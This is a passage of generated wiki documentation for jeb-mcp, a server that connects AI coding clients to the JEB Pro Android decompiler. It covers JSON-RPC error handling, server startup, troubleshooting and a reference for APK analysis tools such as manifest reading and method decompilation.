    style RaiseException fill:#ffe1e1
```

Sources: [jeb-mcp/src/jeb_mcp/server.py:27-54]()

### Error Message Construction

When a JSON-RPC error is received, the client constructs a user-friendly error message:

1. **Extract error components** [server.py:38-40]():
   - `code`: Error code integer
   - `message`: Human-readable error description
   - `data`: Optional additional details

2. **Build pretty message** [server.py:41]():
   - Format: `"JSON-RPC error {code}: {message}"`

3. **Append data if present** [server.py:42-43]():
   - If `data` field exists, append it with newline separator

4. **Raise exception** [server.py:44]():
   - Throw `Exception` with the formatted message

**Example Error Output:**
```
JSON-RPC error -32602: Invalid params
Expected 1 parameter, got 2
```

Sources: [jeb-mcp/src/jeb_mcp/server.py:37-44]()

### Exception Propagation

All exceptions (both from the HTTP layer and JSON-RPC errors) are propagated to the caller:

- **HTTP exceptions**: Connection failures, timeouts, etc. are caught and re-raised [server.py:51-52]()
- **JSON-RPC errors**: Converted to Python exceptions with formatted messages [server.py:44]()
- **Cleanup guaranteed**: The `finally` block ensures `conn.close()` is always called [server.py:53-54]()

Sources: [jeb-mcp/src/jeb_mcp/server.py:51-54]()

---

## LLM Compatibility Features

### None-to-Success Conversion

The client includes a special feature designed to improve compatibility with Large Language Models:

```python
if result is None:
    result = "success"
return result
```

**Location:** [server.py:47-50]()

**Rationale:** LLMs can struggle to interpret empty or null responses. The comment at [server.py:47]() explicitly states:

> NOTE: LLMs do not respond well to empty responses

By replacing `None` results with the string `"success"`, the client ensures that LLMs receive a clear, positive confirmation that an operation completed successfully.

**Affected Operations:**
- Write operations like `rename_class_name`, `rename_method_name`, `rename_field_name` typically return `None` on success
- These now return `"success"` when called through this client

Sources: [jeb-mcp/src/jeb_mcp/server.py:47-50]()

---

## Integration with MCP Tools

### check_connection Tool

The `check_connection` tool demonstrates how the JSON-RPC client is used by MCP tools:

**Diagram: check_connection Tool Implementation**

```mermaid
flowchart LR
    Client["AI Client<br/>(RooCode/Cline)"]
    MCPTool["@mcp.tool()<br/>check_connection"]
    JSONRPCClient["make_jsonrpc_request<br/>('ping')"]
    JEBServer["JEB JSON-RPC Server<br/>(MCP.py)"]
    
    Client -->|"Call check_connection"| MCPTool
    MCPTool -->|"Call make_jsonrpc_request"| JSONRPCClient
    JSONRPCClient -->|"HTTP POST"| JEBServer
    
    JEBServer -->|"Success response"| JSONRPCClient
    JSONRPCClient -->|"Return metadata"| MCPTool
    MCPTool -->|"'Successfully connected to JEB Pro'"| Client
    
    JEBServer -.->|"Connection failed"| JSONRPCClient
    JSONRPCClient -.->|"Exception raised"| MCPTool
    MCPTool -.->|"'Failed to connect! Run Edit->Scripts->MCP'"| Client
```

Sources: [jeb-mcp/src/jeb_mcp/server.py:57-68]()

### Tool Implementation Pattern

The `check_connection` tool [server.py:57-68]() demonstrates the standard pattern for using the JSON-RPC client:

1. **Wrap in try-except** [server.py:60-63](): Call `make_jsonrpc_request` inside try block
2. **Handle success** [server.py:62](): Return user-friendly success message
3. **Handle failure** [server.py:63-68](): Catch exception and return helpful error message with platform-specific keyboard shortcuts
4. **Platform detection** [server.py:64-67](): Provide macOS vs. Windows/Linux specific instructions

**Platform-Specific Shortcuts:**

| Platform | Shortcut | Code Location |
|----------|----------|---------------|
| macOS | `Ctrl+Option+M` | [server.py:65]() |
| Windows/Linux | `Ctrl+Alt+M` | [server.py:67]() |

Sources: [jeb-mcp/src/jeb_mcp/server.py:57-68]()

### Usage by Generated Tools

All tools in `server_generated.py` follow this pattern. They call `make_jsonrpc_request` with appropriate method names and parameters. For example:

- `ping()` calls `make_jsonrpc_request("ping")`
- `get_manifest(filepath)` calls `make_jsonrpc_request("get_manifest", filepath)`
- `rename_class_name(filepath, old_name, new_name)` calls `make_jsonrpc_request("rename_class_name", filepath, old_name, new_name)`

For complete documentation of all available methods, see [API Reference](#4).

Sources: [jeb-mcp/src/jeb_mcp/server.py:15-68]()

---

## Code Entity Reference

The following table maps the key components discussed in this document to their specific code locations:

| Component | Type | Location | Description |
|-----------|------|----------|-------------|
| `make_jsonrpc_request` | Function | [server.py:15-54]() | Main JSON-RPC client function |
| `jsonrpc_request_id` | Global Variable | [server.py:12]() | Request ID counter |
| `check_connection` | MCP Tool | [server.py:57-68]() | Connection verification tool |
| `HTTPConnection` | Class | [server.py:18]() | HTTP client from `http.client` module |
| Error formatting | Code Block | [server.py:37-44]() | JSON-RPC error handling logic |
| LLM compatibility | Code Block | [server.py:47-50]() | None-to-success conversion |
| Connection cleanup | Code Block | [server.py:53-54]() | Finally block for `conn.close()` |

Sources: [jeb-mcp/src/jeb_mcp/server.py:1-92]()

---

# Page: Running the Server

# Running the Server

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [README.md](README.md)
- [jeb-mcp/pyproject.toml](jeb-mcp/pyproject.toml)
- [jeb-mcp/src/jeb_mcp/server.py](jeb-mcp/src/jeb_mcp/server.py)

</details>



This page provides instructions for starting and running the FastMCP server process (`server.py`) that translates MCP protocol requests into JSON-RPC calls to the JEB Pro plugin. For information about configuring external clients to connect to this server, see [Client Configuration](#5). For details about the server's internal architecture and protocol translation mechanism, see [Server Architecture](#3.1).

---

## Prerequisites

Before starting the FastMCP server, ensure the following prerequisites are met:

| Requirement | Minimum Version | Purpose |
|------------|----------------|---------|
| Python | 3.11 or higher | Runtime for FastMCP server |
| uv package manager | Latest | Package management and server execution |
| JEB Pro application | Any supported version | APK decompilation engine |
| JEB MCP.py plugin | - | Must be running on localhost:16161 |

**Critical prerequisite**: The JEB Pro application must be running with the `MCP.py` plugin already started. The FastMCP server acts as a **client** to the JEB plugin's JSON-RPC server, so the plugin must be listening on `http://127.0.0.1:16161/mcp` before starting the FastMCP server.

To verify the JEB plugin is running, check the JEB Pro logger window for this output:

```
[MCP] Plugin loaded
[MCP] Plugin running
[MCP] Server started at http://127.0.0.1:16161
```

For detailed instructions on starting the JEB plugin, see [Installation and Setup](#2.1).

**Sources:** [README.md:10-23](), [jeb-mcp/pyproject.toml:8]()

---

## Starting the Server

### Standard Startup Command

The FastMCP server is launched using the `uv` package manager with the following command structure:

```bash
uv --directory jeb-mcp/src/jeb_mcp run server.py
```

This command must be executed from the **repository root directory** where the `jeb-mcp/` folder is located. The directory structure must match:

```
repository-root/
├── README.md
├── jeb-mcp/
│   ├── pyproject.toml
│   ├── src/
│   │   └── jeb_mcp/
│   │       ├── MCP.py
│   │       ├── server.py
│   │       └── server_generated.py
│   └── uv.lock
└── sample_cline_mcp_settings.json
```

**Sources:** [README.md:34-48](), [README.md:62]()

---

### Command Structure Breakdown

The following diagram shows how the `uv` command is structured and what each component does:

**Diagram: uv Command Components**

```mermaid
graph LR
    UV["uv"]
    DIR["--directory jeb-mcp/src/jeb_mcp"]
    RUN["run"]
    SCRIPT["server.py"]
    
    UV --> DIR
    DIR --> RUN
    RUN --> SCRIPT
    
    DIR_DESC["Specifies working directory<br/>for project resolution"]
    RUN_DESC["Executes script in virtual<br/>environment with dependencies"]
    SCRIPT_DESC["Entry point that initializes<br/>FastMCP with stdio transport"]
    
    DIR -.-> DIR_DESC
    RUN -.-> RUN_DESC
    SCRIPT -.-> SCRIPT_DESC
```

**Sources:** [README.md:62](), [jeb-mcp/src/jeb_mcp/server.py:85-91]()

| Component | Purpose | Details |
|-----------|---------|---------|
| `uv` | Package manager executable | Manages Python environments and dependencies |
| `--directory` | Working directory flag | Sets the project root for dependency resolution |
| `jeb-mcp/src/jeb_mcp` | Project path | Directory containing `pyproject.toml` and source files |
| `run` | Execution command | Runs the script in a managed virtual environment |
| `server.py` | Python script | Entry point for the FastMCP server [jeb-mcp/src/jeb_mcp/server.py:90-91]() |

The `uv run` command automatically:
1. Resolves dependencies from [jeb-mcp/pyproject.toml:5-6]()
2. Creates or reuses a virtual environment
3. Installs `fastmcp>=0.4.1` if not already present
4. Executes `server.py` with `python -m` semantics

**Sources:** [jeb-mcp/pyproject.toml:1-8](), [README.md:62]()

---

## Server Initialization Sequence

When `server.py` is executed, the following initialization sequence occurs:

**Diagram: Server Startup Sequence**

```mermaid
sequenceDiagram
    participant UV as uv process
    participant SERVER as server.py
    participant FASTMCP as FastMCP instance
    participant GENERATED as server_generated.py
    participant STDIO as stdio transport
    
    UV->>SERVER: Execute main()
    activate SERVER
    
    SERVER->>SERVER: Import FastMCP library [line 7]
    SERVER->>FASTMCP: Initialize FastMCP instance [line 10]
    Note over FASTMCP: log_level="ERROR" for Cline compatibility
    
    SERVER->>SERVER: Call generate() [line 82]
    SERVER->>GENERATED: exec(server_generated.py) [line 79]
    activate GENERATED
    GENERATED->>FASTMCP: Register @mcp.tool decorators
    Note over FASTMCP: 16 tools registered
    GENERATED-->>SERVER: Tools registered
    deactivate GENERATED
    
    SERVER->>FASTMCP: mcp.run(transport="stdio") [line 87]
    activate FASTMCP
    FASTMCP->>STDIO: Initialize stdio transport
    Note over STDIO: Server ready to receive<br/>MCP requests on stdin
    FASTMCP-->>SERVER: Blocking event loop
    
    Note over SERVER,STDIO: Server running - awaiting client connections
```

**Sources:** [jeb-mcp/src/jeb_mcp/server.py:1-92]()

### Initialization Steps

1. **FastMCP Instantiation** [jeb-mcp/src/jeb_mcp/server.py:10](): Creates the `mcp` object with identifier `"github.com/flankerhqd/jeb-pro-mcp"` and `log_level="ERROR"` (required for Cline compatibility per issue #81)

2. **Tool Registration** [jeb-mcp/src/jeb_mcp/server.py:76-82](): The `generate()` function executes `server_generated.py` using `exec()`, which dynamically registers 16 MCP tools via `@mcp.tool()` decorators

3. **Transport Binding** [jeb-mcp/src/jeb_mcp/server.py:87](): The `mcp.run(transport="stdio")` call starts the FastMCP server with stdio transport, blocking the main thread to handle incoming requests

**Sources:** [jeb-mcp/src/jeb_mcp/server.py:10](), [jeb-mcp/src/jeb_mcp/server.py:76-82](), [jeb-mcp/src/jeb_mcp/server.py:85-87]()

---

## Communication Flow

Once the server is running, it operates as a stdio-based process that communicates with clients through standard input/output:

**Diagram: Runtime Communication Architecture**

```mermaid
graph TB
    subgraph "Client Process"
        CLIENT["MCP Client<br/>(RooCode/Cline/Cursor)"]
    end
    
    subgraph "FastMCP Server Process (server.py)"
        STDIN["stdin stream"]
        STDOUT["stdout stream"]
        MCP_INSTANCE["FastMCP instance<br/>mcp object"]
        TOOLS["Registered @mcp.tool functions"]
        JSONRPC_CLIENT["make_jsonrpc_request()<br/>[server.py:15-54]"]
        
        STDIN --> MCP_INSTANCE
        MCP_INSTANCE --> TOOLS
        TOOLS --> JSONRPC_CLIENT
        JSONRPC_CLIENT --> STDOUT
    end
    
    subgraph "JEB Pro Application"
        JSONRPC_SERVER["JSON-RPC Server<br/>localhost:16161/mcp"]
    end
    
    CLIENT -->|"MCP protocol<br/>(JSON messages)"| STDIN
    STDOUT -->|"MCP responses<br/>(JSON messages)"| CLIENT
    
    JSONRPC_CLIENT -->|"HTTP POST<br/>JSON-RPC 2.0"| JSONRPC_SERVER
    JSONRPC_SERVER -->|"HTTP response<br/>JSON-RPC result"| JSONRPC_CLIENT
```

**Sources:** [jeb-mcp/src/jeb_mcp/server.py:7](), [jeb-mcp/src/jeb_mcp/server.py:15-54](), [jeb-mcp/src/jeb_mcp/server.py:87]()

The server operates as a **stateless protocol bridge**:
- Receives MCP tool invocations on `stdin`
- Translates them to JSON-RPC calls via `make_jsonrpc_request()` [jeb-mcp/src/jeb_mcp/server.py:15-54]()
- Forwards responses back to the client via `stdout`

**Sources:** [jeb-mcp/src/jeb_mcp/server.py:15-54](), [jeb-mcp/src/jeb_mcp/server.py:87]()

---

## Verifying Connection

After starting the FastMCP server, verify connectivity using the `check_connection` tool:

**Diagram: Connection Verification Flow**

```mermaid
sequenceDiagram
    participant CLIENT as Client (RooCode/Cline)
    participant SERVER as FastMCP Server
    participant CHECK as check_connection() [line 58-68]
    participant JSONRPC as make_jsonrpc_request() [line 15-54]
    participant JEB as JEB Plugin localhost:16161
    
    CLIENT->>SERVER: Invoke check_connection tool
    activate SERVER
    SERVER->>CHECK: Execute function
    activate CHECK
    
    CHECK->>JSONRPC: make_jsonrpc_request("ping")
    activate JSONRPC
    
    JSONRPC->>JEB: HTTP POST /mcp<br/>{"method": "ping", ...}
    
    alt JEB Plugin Running
        JEB-->>JSONRPC: 200 OK<br/>{"result": {...}}
        JSONRPC-->>CHECK: Return metadata
        CHECK-->>SERVER: "Successfully connected to JEB Pro"
    else JEB Plugin Not Running
        JEB-->>JSONRPC: Connection refused
        JSONRPC-->>CHECK: Exception raised
        CHECK-->>SERVER: "Failed to connect to JEB Pro!<br/>Did you run Edit -> Scripts -> MCP (Ctrl+Alt+M)?"
    end
    
    deactivate JSONRPC
    deactivate CHECK
    SERVER-->>CLIENT: Connection status message
    deactivate SERVER
```

**Sources:** [jeb-mcp/src/jeb_mcp/server.py:57-68]()

### Connection Check Implementation

The `check_connection()` function [jeb-mcp/src/jeb_mcp/server.py:57-68]() is a special MCP tool that:

1. Calls `make_jsonrpc_request("ping")` to test connectivity [jeb-mcp/src/jeb_mcp/server.py:61]()
2. Returns success message if the JEB plugin responds
3. Catches exceptions and returns platform-specific help text with keyboard shortcuts:
   - **macOS**: `Ctrl+Option+M` [jeb-mcp/src/jeb_mcp/server.py:65]()
   - **Other platforms**: `Ctrl+Alt+M` [jeb-mcp/src/jeb_mcp/server.py:67]()

This tool is typically auto-approved in client configurations and can be invoked immediately after server startup.

**Sources:** [jeb-mcp/src/jeb_mcp/server.py:57-68]()

---

## Troubleshooting

### Server Won't Start

| Issue | Possible Cause | Solution |
|-------|----------------|----------|
| `ModuleNotFoundError: No module named 'fastmcp'` | Dependencies not installed | Ensure `uv` is installed and run from correct directory |
| `FileNotFoundError: [Errno 2] No such file or directory: 'server.py'` | Wrong working directory | Execute `uv` command from repository root |
| `ImportError` during `generate()` | `server_generated.py` corrupted | Verify [jeb-mcp/src/jeb_mcp/server_generated.py]() exists and is valid Python |

**Sources:** [jeb-mcp/src/jeb_mcp/server.py:1-82]()

---

### Connection Failures

The most common issue is the FastMCP server starting before the JEB plugin is ready. Symptoms include:

```
Failed to connect to JEB Pro! Did you run Edit -> Scripts -> MCP (Ctrl+Alt+M) to start the server?
```

**Diagnosis steps:**

1. **Verify JEB plugin is running**: Check JEB Pro's logger window for `[MCP] Server started at http://127.0.0.1:16161`

2. **Test direct connectivity**: Use `curl` or browser to test if the JEB plugin responds:
   ```bash
   curl -X POST http://127.0.0.1:16161/mcp \
     -H "Content-Type: application/json" \
     -d '{"jsonrpc":"2.0","method":"ping","params":[],"id":1}'
   ```
   Expected response:
   ```json
   {"jsonrpc":"2.0","result":{...},"id":1}
   ```

3. **Check for port conflicts**: Verify nothing else is using port 16161:
   ```bash
   # Linux/macOS
   lsof -i :16161
   
   # Windows
   netstat -ano | findstr :16161
   ```

4. **Firewall issues**: Ensure localhost connections are allowed (rarely an issue, but possible with strict security software)

**Sources:** [jeb-mcp/src/jeb_mcp/server.py:57-68](), [jeb-mcp/src/jeb_mcp/server.py:18]()

---

### JSON-RPC Request Failures

If the server starts but tool invocations fail, examine the error structure returned by `make_jsonrpc_request()`:

**Diagram: Error Handling in make_jsonrpc_request**

```mermaid
graph TB
    START["make_jsonrpc_request(method, *params)"]
    CONN["HTTPConnection('localhost', 16161)"]
    POST["POST /mcp with JSON-RPC request"]
    READ["Read response"]
    
    CHECK_ERROR{"Response contains<br/>'error' field?"}
    
    EXTRACT_ERROR["Extract error.code, error.message, error.data"]
    FORMAT["Format as: 'JSON-RPC error {code}: {message}\n{data}'"]
    RAISE["Raise Exception with formatted message"]
    
    EXTRACT_RESULT["Extract result from response"]
    CHECK_NULL{"result is None?"}
    RETURN_SUCCESS["Return 'success'"]
    RETURN_RESULT["Return result"]
    
    CLOSE["conn.close() in finally block"]
    
    START --> CONN
    CONN --> POST
    POST --> READ
    READ --> CHECK_ERROR
    
    CHECK_ERROR -->|Yes| EXTRACT_ERROR
    EXTRACT_ERROR --> FORMAT
    FORMAT --> RAISE
    RAISE --> CLOSE
    
    CHECK_ERROR -->|No| EXTRACT_RESULT
    EXTRACT_RESULT --> CHECK_NULL
    CHECK_NULL -->|Yes| RETURN_SUCCESS
    CHECK_NULL -->|No| RETURN_RESULT
    RETURN_SUCCESS --> CLOSE
    RETURN_RESULT --> CLOSE
```

**Sources:** [jeb-mcp/src/jeb_mcp/server.py:15-54]()

The `make_jsonrpc_request()` function [jeb-mcp/src/jeb_mcp/server.py:15-54]() provides detailed error messages:

```python
# Example error response structure
{
  "jsonrpc": "2.0",
  "error": {
    "code": -32601,
    "message": "Method not found",
    "data": "Additional context about the error"
  },
  "id": 1
}
```

Common error codes:
- **-32700**: Parse error (invalid JSON)
- **-32600**: Invalid Request (malformed JSON-RPC)
- **-32601**: Method not found (tool name typo or not registered)
- **-32602**: Invalid params (wrong number or type of arguments)
- **-32603**: Internal error (JEB API exception)

**Sources:** [jeb-mcp/src/jeb_mcp/server.py:37-44]()

---

### Empty Response Handling

The FastMCP server includes a workaround for LLM compatibility [jeb-mcp/src/jeb_mcp/server.py:47-49]():

```python
result = data["result"]
# NOTE: LLMs do not respond well to empty responses
if result is None:
    result = "success"
return result
```

This ensures that operations returning `None` (like rename operations) are converted to the string `"success"`, preventing LLM clients from misinterpreting empty responses as failures.

**Sources:** [jeb-mcp/src/jeb_mcp/server.py:46-50]()

---

## Server Shutdown

The FastMCP server runs as a blocking process with no explicit shutdown command. To stop the server:

1. **Keyboard interrupt**: Press `Ctrl+C` in the terminal where the server is running
2. **Process termination**: Kill the process via task manager or `kill` command
3. **Client disconnect**: Most MCP clients automatically terminate the server process when disconnecting

The server is **stateless**, so it can be stopped and restarted at any time without losing data (all state is maintained in the JEB Pro plugin).

**Note**: Stopping the FastMCP server does **not** stop the JEB Pro plugin. The JEB plugin continues running on port 16161 until explicitly stopped via the plugin's `term()` method (which occurs when JEB Pro is closed) or by running the stop command in JEB's script interface.

**Sources:** [jeb-mcp/src/jeb_mcp/server.py:85-91]()

---

# Page: API Reference

# API Reference

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [README.md](README.md)
- [jeb-mcp/src/jeb_mcp/MCP.py](jeb-mcp/src/jeb_mcp/MCP.py)
- [jeb-mcp/src/jeb_mcp/server_generated.py](jeb-mcp/src/jeb_mcp/server_generated.py)

</details>



This page provides complete reference documentation for all 16 tools/methods exposed by the jebmcp system. These methods are available to MCP clients (RooCode, Cline, Cursor) via the FastMCP server and are ultimately implemented by the JEB Pro plugin.

For information about client configuration and permission settings, see [Configuration Schema Reference](#5.3). For implementation details of the JSON-RPC protocol, see [JSON-RPC Server](#2.2). For information about running the FastMCP server, see [Running the Server](#3.3).

## Overview of API Architecture

The API surface consists of 16 methods defined in [jeb-mcp/src/jeb_mcp/server_generated.py:1-303]() and implemented in [jeb-mcp/src/jeb_mcp/MCP.py:327-812](). Each method is exposed at two levels:

```mermaid
graph LR
    Client["MCP Client<br/>(RooCode/Cline/Cursor)"]
    MCPTool["@mcp.tool() decorator<br/>in server_generated.py"]
    JSONRPCCall["make_jsonrpc_request()<br/>HTTP POST to :16161/mcp"]
    JSONRPCImpl["@jsonrpc decorator<br/>in MCP.py"]
    JEBCore["JEB Core APIs<br/>(IApkUnit, DecompilerHelper)"]
    
    Client -->|"MCP Protocol (stdio)"| MCPTool
    MCPTool -->|"Calls"| JSONRPCCall
    JSONRPCCall -->|"JSON-RPC 2.0 (HTTP)"| JSONRPCImpl
    JSONRPCImpl -->|"Uses"| JEBCore
```

**Sources:** [jeb-mcp/src/jeb_mcp/server_generated.py:1-303](), [jeb-mcp/src/jeb_mcp/MCP.py:91-161]()

## Method Categories

The 16 methods are organized into seven functional categories:

| Category | Methods | Read/Write | Primary Use Case |
|----------|---------|------------|------------------|
| **Connectivity** | `ping`, `check_connection` | Read | Health checks and connection verification |
| **Manifest Analysis** | `get_manifest`, `get_all_exported_activities`, `get_exported_activities_count`, `get_an_exported_activity_by_index` | Read | Android manifest inspection and attack surface enumeration |
| **Decompilation** | `get_class_decompiled_code`, `get_method_decompiled_code` | Read | Source code reconstruction |
| **Code Navigation** | `get_method_callers`, `get_method_overrides` | Read | Cross-reference analysis and call graph traversal |
| **Class Introspection** | `get_superclass`, `get_interfaces`, `get_class_methods`, `get_class_fields` | Read | Class structure analysis |
| **Refactoring** | `rename_class_name`, `rename_method_name`, `rename_class_field` | Write | Code transformation and readability improvement |
| **Common Requirements** | All methods require `filepath` parameter (absolute path to APK) | N/A | APK artifact management |

**Sources:** [jeb-mcp/src/jeb_mcp/server_generated.py:1-303](), [README.md:66-102]()

## Common Patterns and Requirements

### Filepath Parameter

All methods (except `ping`) require a `filepath` parameter that specifies the absolute path to the target APK file. This path is used by [jeb-mcp/src/jeb_mcp/MCP.py:361-404]() to load or retrieve the APK artifact.

**Example:**
```
filepath: "/home/user/samples/target.apk"  ✓ Valid (absolute path)
filepath: "target.apk"                      ✗ Invalid (relative path)
filepath: "~/samples/target.apk"            ✗ Invalid (tilde expansion not supported)
```

### Signature Format

Many methods require Java-style internal addresses to identify code entities. The format is:

```mermaid
graph TB
    Package["Package:<br/>Lcom/example/app/"]
    Class["Class/Type:<br/>Lcom/example/app/MainActivity;"]
    Method["Method:<br/>Lcom/example/app/MainActivity;->onCreate(Landroid/os/Bundle;)V"]
    Field["Field:<br/>Lcom/example/app/MainActivity;->mFlag:Z"]
    
    Package -->|"Add class name + ;"| Class
    Class -->|"Add ->methodName(params)returnType"| Method
    Class -->|"Add ->fieldName:type"| Field
```

For detailed signature format rules, see [Signature Format Reference](#4.7).

**Sources:** [jeb-mcp/src/jeb_mcp/server_generated.py:80-86](), [jeb-mcp/src/jeb_mcp/MCP.py:528-533]()

### Error Handling

All methods may raise JSON-RPC errors with the following standard codes:

| Error Code | Description | Common Causes |
|------------|-------------|---------------|
| `-32601` | Method not found | Invalid method name in request |
| `-32602` | Invalid params | Wrong parameter count or types |
| `-32603` | Internal error | JEB API failure, file not found, invalid signature |
| `-32700` | Parse error | Malformed JSON in request |
| `-32600` | Invalid Request | Missing required fields or invalid JSON-RPC version |

**Sources:** [jeb-mcp/src/jeb_mcp/MCP.py:83-151]()

---

## Connectivity and Health

### ping

**Signature:**
```python
@mcp.tool()
def ping() -> str
```

**Description:**  
Simple health check that verifies the JSON-RPC server is running and responsive. Returns the string `"pong"`.

**Parameters:** None

**Returns:** `str` - Always returns `"pong"`

**Implementation:** [jeb-mcp/src/jeb_mcp/MCP.py:327-330]()  
**Tool Definition:** [jeb-mcp/src/jeb_mcp/server_generated.py:8-11]()

**Example Usage:**
```python
# FastMCP client call
result = mcp.call_tool("ping")
# Returns: "pong"
```

**Use Cases:**
- Verify JSON-RPC server on `127.0.0.1:16161` is accepting connections
- Confirm JEB Pro MCP.py plugin is loaded and running
- Network connectivity test before attempting expensive operations

### check_connection

**Note:** This method is referenced in client configurations ([README.md:67,85]()) but is not implemented in the codebase. Clients should use `ping` for connectivity testing.

**Sources:** [jeb-mcp/src/jeb_mcp/MCP.py:327-330](), [jeb-mcp/src/jeb_mcp/server_generated.py:8-11]()

---

## Manifest and Activity Analysis

### get_manifest

**Signature:**
```python
@mcp.tool()
def get_manifest(filepath: Annotated[str, "full apk file path."]) -> str
```

**Description:**  
Retrieves and returns the complete AndroidManifest.xml file contents as a string. The manifest is parsed by JEB and formatted as readable XML.

**Parameters:**
- `filepath` (str): Absolute path to APK file

**Returns:** `str` - Complete AndroidManifest.xml contents, or `None` if the file is not an APK or has no manifest

**Implementation:** [jeb-mcp/src/jeb_mcp/MCP.py:406-432]()  
**Tool Definition:** [jeb-mcp/src/jeb_mcp/server_generated.py:14-17]()

**Caching:** The manifest is cached in `apk_cached_data` dictionary and reused for subsequent calls with the same APK. Cache is cleared when a new APK is loaded ([jeb-mcp/src/jeb_mcp/MCP.py:422-432]()).

**Example Usage:**
```python
manifest = mcp.call_tool("get_manifest", "/path/to/app.apk")
# Returns: '<?xml version="1.0" encoding="utf-8"?>\n<manifest xmlns:android="http://schemas.android.com/apk/res/android" ...'
```

**Sources:** [jeb-mcp/src/jeb_mcp/MCP.py:406-432](), [jeb-mcp/src/jeb_mcp/server_generated.py:14-17]()

### get_all_exported_activities

**Signature:**
```python
@mcp.tool()
def get_all_exported_activities(filepath: Annotated[str, "full apk file path."]) -> list[str]
```

**Description:**  
Analyzes the AndroidManifest.xml and returns a list of all exported Activity component names. An Activity is considered exported if:
- It explicitly sets `android:exported="true"`, OR
- It omits `android:exported` but includes at least one `<intent-filter>` (implicit export)

Activities with `android:exported="false"` are never included, even if they have intent filters.

**Activity Name Normalization:**

```mermaid
graph TB
    Input["Activity Name<br/>in Manifest"]
    
    Case1["Starts with '.'<br/>(e.g., '.MainActivity')"]
    Case2["Contains no '.'<br/>(e.g., 'MainActivity')"]
    Case3["Full qualified name<br/>(e.g., 'com.example.MainActivity')"]
    
    Result1["Prepend package name<br/>→ 'com.example.app.MainActivity'"]
    Result2["Add both forms:<br/>- 'MainActivity'<br/>- 'com.example.app.MainActivity'"]
    Result3["Use as-is<br/>→ 'com.example.MainActivity'"]
    
    Input --> Case1
    Input --> Case2
    Input --> Case3
    
    Case1 --> Result1
    Case2 --> Result2
    Case3 --> Result3
```

**Parameters:**
- `filepath` (str): Absolute path to APK file

**Returns:** `list[str]` - List of fully qualified Activity class names

**Implementation:** [jeb-mcp/src/jeb_mcp/MCP.py:435-507]()  
**Tool Definition:** [jeb-mcp/src/jeb_mcp/server_generated.py:20-33]()

**Caching:** Results are cached in `apk_cached_data["exported_activities"]` ([jeb-mcp/src/jeb_mcp/MCP.py:465-506]()).

**Example Usage:**
```python
activities = mcp.call_tool("get_all_exported_activities", "/path/to/app.apk")
# Returns: ['com.example.app.MainActivity', 'com.example.app.LoginActivity', ...]
```

**Sources:** [jeb-mcp/src/jeb_mcp/MCP.py:435-507](), [jeb-mcp/src/jeb_mcp/server_generated.py:20-33]()

### get_exported_activities_count

**Signature:**
```python
@mcp.tool()
def get_exported_activities_count(filepath: Annotated[str, "full apk file path."]) -> int
```

**Description:**  
Returns the count of exported activities without retrieving the full list. Internally calls `get_all_exported_activities()` and returns the length.

**Parameters:**
- `filepath` (str): Absolute path to APK file

**Returns:** `int` - Number of exported activities

**Implementation:** [jeb-mcp/src/jeb_mcp/MCP.py:510-513]()  
**Tool Definition:** [jeb-mcp/src/jeb_mcp/server_generated.py:36-49]()

**Example Usage:**
```python
count = mcp.call_tool("get_exported_activities_count", "/path/to/app.apk")
# Returns: 5
```

**Sources:** [jeb-mcp/src/jeb_mcp/MCP.py:510-513](), [jeb-mcp/src/jeb_mcp/server_generated.py:36-49]()

### get_an_exported_activity_by_index

**Signature:**
```python
@mcp.tool()
def get_an_exported_activity_by_index(
    filepath: Annotated[str, "full apk file path."],
    index: Annotated[int, "index"]
) -> str
```

**Description:**  
Retrieves a single exported activity by zero-based index. Useful for iterating through activities without loading the entire list into memory.

**Parameters:**
- `filepath` (str): Absolute path to APK file
- `index` (int): Zero-based index (0 to count-1)

**Returns:** `str` - Activity class name, or `None` if index is out of bounds

**Implementation:** [jeb-mcp/src/jeb_mcp/MCP.py:516-522]()  
**Tool Definition:** [jeb-mcp/src/jeb_mcp/server_generated.py:52-68]()

**Example Usage:**
```python
activity = mcp.call_tool("get_an_exported_activity_by_index", "/path/to/app.apk", 0)
# Returns: "com.example.app.MainActivity"
```

**Sources:** [jeb-mcp/src/jeb_mcp/MCP.py:516-522](), [jeb-mcp/src/jeb_mcp/server_generated.py:52-68]()

---

## Code Decompilation

### get_method_decompiled_code

**Signature:**
```python
@mcp.tool()
def get_method_decompiled_code(
    filepath: Annotated[str, "full apk file path."],
    method_signature: Annotated[str, "fully-qualified signature e.g. Lcom/abc/Foo;->bar(I[JLjava/Lang/String;)V"]
) -> str
```

**Description:**  
Decompiles a single method from the APK and returns the Java source code. Uses JEB's `DecompilerHelper` to perform decompilation.

**Method Signature Format:**
```
Lcom/example/MainActivity;->onCreate(Landroid/os/Bundle;)V
└─────────┬─────────────┘  └──┬───┘ └────────┬─────────┘ └┬┘
     Class Name          Method Name    Parameters      Return Type
```

**Parameters:**
- `filepath` (str): Absolute path to APK file
- `method_signature` (str): Fully-qualified method signature in Java internal format

**Returns:** `str` - Decompiled Java source code, or `None` if method not found or decompilation fails

**Implementation:** [jeb-mcp/src/jeb_mcp/MCP.py:525-558]()  
**Tool Definition:** [jeb-mcp/src/jeb_mcp/server_generated.py:71-93]()

**Decompilation Flow:**

```mermaid
sequenceDiagram
    participant Client
    participant getOrLoadApk
    participant IDexUnit
    participant DecompilerHelper
    participant IMethod
    
    Client->>getOrLoadApk: Load APK
    getOrLoadApk-->>Client: IApkUnit
    Client->>IDexUnit: getDex()
    Client->>IDexUnit: getMethod(signature)
    IDexUnit-->>Client: IMethod or null
    Client->>DecompilerHelper: getDecompiler(codeUnit)
    Client->>DecompilerHelper: decompileMethod(signature)
    DecompilerHelper-->>Client: boolean (success/failure)
    Client->>DecompilerHelper: getDecompiledMethodText(signature)
    DecompilerHelper-->>Client: Decompiled source code
```

**Example Usage:**
```python
code = mcp.call_tool(
    "get_method_decompiled_code",
    "/path/to/app.apk",
    "Lcom/example/MainActivity;->onCreate(Landroid/os/Bundle;)V"
)
# Returns: "protected void onCreate(Bundle savedInstanceState) {\n    super.onCreate(savedInstanceState);\n    ..."
```

**Sources:** [jeb-mcp/src/jeb_mcp/MCP.py:525-558](), [jeb-mcp/src/jeb_mcp/server_generated.py:71-93]()

### get_class_decompiled_code

**Signature:**
```python
@mcp.tool()
def get_class_decompiled_code(
    filepath: Annotated[str, "full apk file path."],
    class_signature: Annotated[str, "fully-qualified signature e.g. Lcom/abc/Foo;"]
) -> str
```

**Description:**  
Decompiles an entire class from the APK and returns the complete Java source code including all methods, fields, and nested classes.

**Class Signature Format:**
```
